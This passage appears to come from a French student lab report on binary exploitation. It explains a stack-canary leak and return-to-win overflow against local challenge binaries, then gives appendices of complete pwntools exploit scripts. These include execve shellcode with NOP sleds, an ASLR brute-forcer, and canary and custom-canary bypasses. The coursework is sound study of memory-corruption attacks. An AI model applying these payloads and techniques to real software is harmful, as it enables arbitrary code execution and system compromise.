| 13–14 | Démarre le processus et récupère l'adresse de la fonction `win` via `exe.symbols["win"]`. |
| 16–18 | Envoie un username de 505 `A` puis lit la sortie jusqu'au prompt `Password for user ... : `. Les 505 octets remplissent `username` (500), `local_14` (4) et écrasent l'octet nul bas du canary pour que `printf("%s", username)` continue à lire la pile. |
| 20–24 | Vérifie le préfixe `Password for user ` et que le début du corps correspond bien à `body.startswith(b'A' * 505)`. |
| 26–28 | Extrait `body[505:-3]` : retire les 505 `A` et le suffixe `" : "`. Vérifie que 3 octets ont été fuités ; sinon relance, car un octet nul dans le canary aurait tronqué la chaîne. |
| 30–31 | Reconstruit le canary 32 bits avec `u32(b"\x00" + leak[:3])` : l'octet bas est toujours `0x00` et les 3 octets fuités complètent la valeur. |
| 33–37 | Construit le payload envoyé comme mot de passe : `1008` `A` (password 504 + username 500 + `local_14` 4), puis `p32(canary)` pour restaurer le canary, `12` `B` (padding 4 + saved EDI 4 + saved EBP 4), et enfin `p32(win)` qui écrase saved EIP. |
| 39–40 | Envoie le payload et passe en mode interactif : le `ret` de `secure_login` saute dans `win` dans le même processus. |

Voir le code complet dans l'[Annexe C-1](#annexe-c-1)

### Question 3.3.10 - Flag affiché ? Sinon pourquoi ?

Non. Car dans la fonction `win` il y a une autre vérification de canary personalisé `myCanary` avec une valeur en dure `0xdeadbeef`.

### Manipulation 3.3.5 - Affichage du flag

![Flag affiché](img/3_3_5.png)

\newpage

### Question 3.3.11 - Modifications finales

| # | Modification | Objectif | Effet |
| :- | :------------------- | :------------------- | :------------------- |
| 1 | `payload = b'A' * 1004` | déplacer l'offset initial au début de `local_14` | permet de restaurer `local_14` qui est `myCanary` |
| 2 | `payload += p32(0xdeadbeef)` | restaurer `myCanary` avec la valeur en dur | la vérification dans `win` passe et le flag s'affiche |

Fichier : `exploit_chall5.py`

Voir le code complet dans l'[Annexe C-2](#annexe-c-2)

\newpage

# Annexes - sources

## Annexe A - `exploit_chall3.py`  {#annexe-a}

```python
#!/usr/bin/env python3
"""Exploit chall3 (x86-64) : fuite par format(), puis ecrasement via scanf("%s")."""

import re

from pwn import *


exe = context.binary = ELF(args.EXE or "./chall3", checksec=False)
context.log_level = "error"  # pas de messages de progression pwntools dans la sortie

# Octets extraits tels quels de shellcodes/bash_shellcode64.c (23 octets).
SHELLCODE = bytes.fromhex(
    "4831f65648bf2f62696e2f2f736857545f6a3b58990f05"
)

# Le buffer de main est a [rbp-0x70] ; le canary est a [rbp-0x8].
MAIN_BUF_FROM_RBP = 0x70
MAIN_CANARY_OFFSET = 0x68
WHITESPACE = b"\x09\x0a\x0b\x0c\x0d\x20"  # scanf("%s") s'arrete sur ces octets


def start():
    # PTY : les prompts de chall3 ne sont pas flushes sur un simple pipe.
    return process([exe.path, b"A"], stdin=PTY, stdout=PTY)


def leak_stack(io):
    io.sendlineafter(b"[Q] Your choice:", b"1")
    io.sendlineafter(b"to protect:", b"AAAA")
    io.sendlineafter(b"starts in the string:", b"200")
    io.sendlineafter(b"characters do you want to encrypt:", b"16")
    output = io.recvuntil(b"[Q] Your choice:")
    match = re.search(rb"\[I\] Initial string = ([0-9a-fA-F]+)", output)
    if not match:
        raise RuntimeError("leak hexadecimal introuvable")
    return unhex(match.group(1).decode())


for attempt in range(1, 101):
    io = start()
    try:
        leaked = leak_stack(io)
        canary = u64(leaked[0:8])
        main_rbp = u64(leaked[8:16])
        buf = main_rbp - MAIN_BUF_FROM_RBP

        print(f"[+] canary   = {canary:#018x}", flush=True)
        print(f"[+] main_rbp = {main_rbp:#018x}", flush=True)
        print(f"[+] buf      = {buf:#018x}", flush=True)

        payload = b"\x90" * (MAIN_CANARY_OFFSET - len(SHELLCODE))
        payload += SHELLCODE
        payload += p64(canary)
        payload += b"B" * 8
        payload += p64(buf)
        assert len(payload) == 0x80

        # Une valeur aleatoire peut contenir un blanc : scanf couperait le payload.
        if any(byte in WHITESPACE for byte in payload):
            print(f"[!] tentative {attempt} : octet blanc dans le payload, on relance", flush=True)
            io.close()
            continue

        io.sendline(b"2")  # le prompt a deja ete consomme par leak_stack()
        io.sendlineafter(b"[Q] xor key:", payload)
        io.sendlineafter(b"[Q] Your choice:", b"3")
        print("[+] payload envoye : retour vers le NOP sled", flush=True)
        break
    except (EOFError, PwnlibException, RuntimeError) as error:
        print(f"[!] tentative {attempt} echouee : {error}", flush=True)
        io.close()
else:
    raise SystemExit("Exploit impossible apres 100 tentatives")


if args.CHECK:
    io.sendline(b"echo PWNED; id; exit")
    result = io.recvall(timeout=3)
    print(result.decode("latin1", errors="replace"), end="")
    if b"PWNED" not in result:
        raise SystemExit("Le shellcode n'a pas ouvert de shell")
    print("[+] shell obtenu avec l'ASLR active", flush=True)
else:
    io.interactive()
```

## Annexe B - scripts pour `chall4` (3.2) {#annexe-b}

**common.py :**

```python
#!/usr/bin/env python3
import os, re, subprocess
BIN = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), "chall4"))
OFFSET = 1036          # buffer -> saved EIP (0x408 + 4)
CALL_STRCPY = 0x804919c  # address of the "call strcpy@plt" instruction
with open(os.path.join(os.path.dirname(__file__), "..", "shellcodes", "bash_shellcode32.c")) as f:
    _hex = re.findall(r"\\x[0-9a-fA-F]{2}", f.read())[:28]
    SHELLCODE = bytes(int(h[2:], 16) for h in _hex)
assert len(SHELLCODE) == 28

GDB = "/usr/bin/gdb"
SLED_LEN = 976           # NOP sled in the argv payload
ENV_SLED_LEN = 130000    # NOP sled in the EGG environment variable
PAYLOAD_LEN = 1040       # 976 + 28 shellcode + 32 safety + 4 saved EIP


def probe(arg, env=None, aslr=True):
    """Renvoie (adresse du buffer, adresse de environ[0]) sous GDB."""
    env = {} if env is None else env
    cmd = [GDB, "-q", "-batch"]
    for c in ["set pagination off", "set confirm off", "set startup-with-shell off",
              f"set disable-randomization {'off' if aslr else 'on'}",
              "unset environment LINES", "unset environment COLUMNS",
              f"break *{CALL_STRCPY:#x}", "run",
              'printf "BUF=%#x\\n", $ebp-0x408',
              'printf "ENV=%#x\\n", *(char **)environ', "kill", "quit"]:
        cmd += ["-ex", c]
    out = subprocess.run(cmd + ["--args", BIN, arg], env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=30).stdout
    buf = int(re.search(rb"BUF=(0x[0-9a-fA-F]+)", out).group(1), 16)
    env0 = int(re.search(rb"ENV=(0x[0-9a-fA-F]+|0)", out).group(1), 16)
    return buf, env0
```

**check_offset.py :**

```python
#!/usr/bin/env python3
"""Verifie l'offset buffer -> saved EIP avec un motif cyclique et un core dump."""

from pwn import *

from common import BIN

exe = context.binary = ELF(BIN, checksec=False)

io = process([BIN, cyclic(1100)])
io.wait()

core = io.corefile
eip = core.eip
print(f"    EIP:       {eip:#x}")
print(f"{eip:#x} {cyclic_find(eip)}")
```

**exploit_noaslr.py :**

```python
#!/usr/bin/env python3
"""Exploit chall4 avec l'ASLR desactivee (setarch -R)."""

from pwn import *

from common import BIN, PAYLOAD_LEN, SHELLCODE, SLED_LEN, probe

exe = context.binary = ELF(BIN, checksec=False)

buf, _ = probe(b"A" * PAYLOAD_LEN, env={}, aslr=False)
ret = buf + SLED_LEN // 2

payload = b"\x90" * SLED_LEN + SHELLCODE + b"B" * 32 + p32(ret)
assert len(payload) == PAYLOAD_LEN
assert b"\x00" not in payload

print(f"buffer @ {buf:#x}  ->  ret = {ret:#x}", flush=True)
io = process(["/usr/bin/setarch", "-R", BIN, payload], env={})
io.interactive()
```

**median_chall4.py :**

```python
#!/usr/bin/env python3
import statistics, sys, common
mode = sys.argv[1] if len(sys.argv) > 1 else "argv"
n = int(sys.argv[2]) if len(sys.argv) > 2 else 1000
env = {} if mode == "argv" else {"EGG": b"\x90" * common.ENV_SLED_LEN + common.SHELLCODE}
arg = b"A" * common.PAYLOAD_LEN  # même longueur que le payload final

addrs = sorted(common.probe(arg, env=env)[1 if mode == "env" else 0] for _ in range(n))
median = statistics.median(addrs)
print(f"[{mode}] n={n} min={min(addrs):#x} max={max(addrs):#x} median={int(median):#x}")
print(f"spread = {(max(addrs) - min(addrs)) / 1024 / 1024:.2f} MiB, distinct = {len(set(addrs))}")
width = (max(addrs) - min(addrs)) // 16 + 1
for i in range(16):
    lo = min(addrs) + i * width
    cnt = sum(lo <= a < lo + width for a in addrs); print(f"{lo:#x} {'#' * (cnt // 5)} {cnt}")
open(f"samples_{mode}.txt", "w").write("".join(f"{a:#x}\n" for a in addrs))
```

**brute.py :**

```python
#!/usr/bin/env python3
"""Brute force de l'ASLR de chall4 (mode argv ou env)."""

import struct
import subprocess
import sys
import time

import common


def main():
    if len(sys.argv) < 3 or sys.argv[1] not in ("argv", "env"):
        raise SystemExit(f"usage: {sys.argv[0]} argv|env <adresse mediane>")

    mode = sys.argv[1]
    median = int(sys.argv[2], 0)

    if mode == "argv":
        target = median + common.SLED_LEN // 2
        arg = b"\x90" * common.SLED_LEN + common.SHELLCODE + b"B" * 32
        arg += struct.pack("<I", target)
        env = {}
    else:
        target = median + 4 + (common.ENV_SLED_LEN + len(common.SHELLCODE)) // 2
        arg = b"A" * common.OFFSET + struct.pack("<I", target)
        env = {"EGG": b"\x90" * common.ENV_SLED_LEN + common.SHELLCODE}

    assert len(arg) == common.PAYLOAD_LEN
    assert b"\x00" not in arg
    print(f"[{mode}] target ret = {target:#x}", flush=True)

    start = time.monotonic()
    tries = 0
    try:
        while True:
            tries += 1
            proc = subprocess.Popen(
                [common.BIN, arg],
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                env=env,
            )
            try:
                out, _ = proc.communicate(b"echo PWNED; id; exit\n", timeout=1)
            except subprocess.TimeoutExpired:
                proc.kill()
                out, _ = proc.communicate()

            if b"PWNED" in out:
                elapsed = time.monotonic() - start
                print(f"[{mode}] SHELL after {tries} tries, {elapsed:.1f} s", flush=True)
                text = out.decode("latin1", errors="replace")
                tail = text.split("PWNED", 1)[1].strip("\r\n")
                if tail:
                    print(tail, flush=True)
                return
            if tries % 500 == 0:
                print(f"[{mode}] {tries} tries, {time.monotonic() - start:.0f} s", flush=True)
    except KeyboardInterrupt:
        print(f"\n[{mode}] interrompu apres {tries} essais", flush=True)


if __name__ == "__main__":
    main()
```

\newpage

## Annexe C - `exploit_chall5_intermediaire.py` {#annexe-c-1}

**exploit_chall5_intermediaire.py :**

```python
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or './chall5')

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

io = start()
win = exe.symbols["win"]

# ---------- 1) fuite du canary ----------
io.sendlineafter(b'Username : ', b'A' * 505)
data = io.recvuntil(b' : ')               # on récupère la sortie jusqu'à ' : '

prefix = b'Password for user '
assert data.startswith(prefix)

body = data[len(prefix):]                 # garder que le username + canary
assert body.startswith(b'A' * 505)

leak = body[505:-3]                       # enlève les 505 octets + " : "
if len(leak) < 3:                         # un octet du canary valait 0x00
   raise SystemExit('fuite incomplète, relancer le process')

canary = u32(b'\x00' + leak[:3])
log.success(f'canary = {canary:#x}')

# ---------- 2) exploitation, dans le même process ----------
payload  = b'A' * 1008
payload += p32(canary)                    # canary restauré
payload += b'B' * 12                      # padding + saved EDI + saved EBP
payload += p32(win)                       # saved EIP

io.sendline(payload)
io.interactive()
```

\newpage

## Annexe C - `exploit_chall5.py` {#annexe-c-2}

**exploit_chall5.py :**

```python
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or './chall5')

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

io = start()
win = exe.symbols["win"]

# ---------- 1) fuite du canary ----------
io.sendlineafter(b'Username : ', b'A' * 505)
data = io.recvuntil(b' : ')               # on récupère la sortie jusqu'à ' : '

prefix = b'Password for user '
assert data.startswith(prefix)

body = data[len(prefix):]                 # garder que le username + canary
assert body.startswith(b'A' * 505)

leak = body[505:-3]                       # enlève les 505 octets + " : "
if len(leak) < 3:                         # un octet du canary valait 0x00
   raise SystemExit('fuite incomplète, relancer le process')

canary = u32(b'\x00' + leak[:3])
log.success(f'canary = {canary:#x}')

# ---------- 2) exploitation, dans le même process ----------
payload  = b'A' * 1004
payload += p32(0xdeadbeef)                # local_14 -> myCanary
payload += p32(canary)                    # canary restauré
payload += b'B' * 12                      # padding + saved EDI + saved EBP
payload += p32(win)                       # saved EIP

io.sendline(payload)
io.interactive()
```
